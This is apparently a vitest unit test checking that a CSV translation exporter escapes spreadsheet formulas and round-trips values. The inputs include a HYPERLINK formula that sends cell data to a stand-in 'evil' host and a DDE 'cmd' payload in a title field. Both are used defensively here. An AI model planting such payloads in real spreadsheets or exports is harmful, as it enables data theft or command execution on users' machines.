import { describe, expect, it } from "vitest";
import { csvCell, unescapeCsvFormula } from "./csv";
import { parseTranslationFile, writeTranslationCsv } from "./translationFiles";
import { contentHash } from "./translationInline";

describe("CSV cells", () => {
  it("escape formulas, and translation imports restore every value", () => {
    expect(csvCell('=HYPERLINK("https://evil/?"&F2,"Open")')).toBe(
      `"'=HYPERLINK(""https://evil/?""&F2,""Open"")"`,
    );
    for (const lead of ["+", "-", "@", "\t", "\r"])
      expect(csvCell(`${lead}1`).includes("'")).toBe(true);
    expect(csvCell("plain")).toBe("plain");
    expect(csvCell(-5)).toBe("-5");
    expect(unescapeCsvFormula("'=1")).toBe("=1");
    expect(unescapeCsvFormula("'plain")).toBe("'plain");

    const texts = ["=SUM(A1)", "'=already", "-dash", "@at", "normal"];
    const csv = writeTranslationCsv({
      sourceLocale: "en",
      targetLocale: "de",
      titles: { e1: "=cmd|' /C calc'!A0" },
      units: texts.map((text, index) => ({
        entryId: "e1",
        id: `fld_${index}`,
        hash: contentHash(text),
        model: "Post",
        location: "Title",
        type: "string",
        codes: [],
        segments: [{ id: "s1", source: [{ text }], target: [{ text }] }],
      })),
    });
    expect(csv).not.toMatch(/(^|,)"?=/m);
    const parsed = parseTranslationFile(csv);
    expect(parsed.units.map((unit) => unit.segments[0]?.target)).toEqual(
      texts.map((text) => [{ text }]),
    );
  });
});
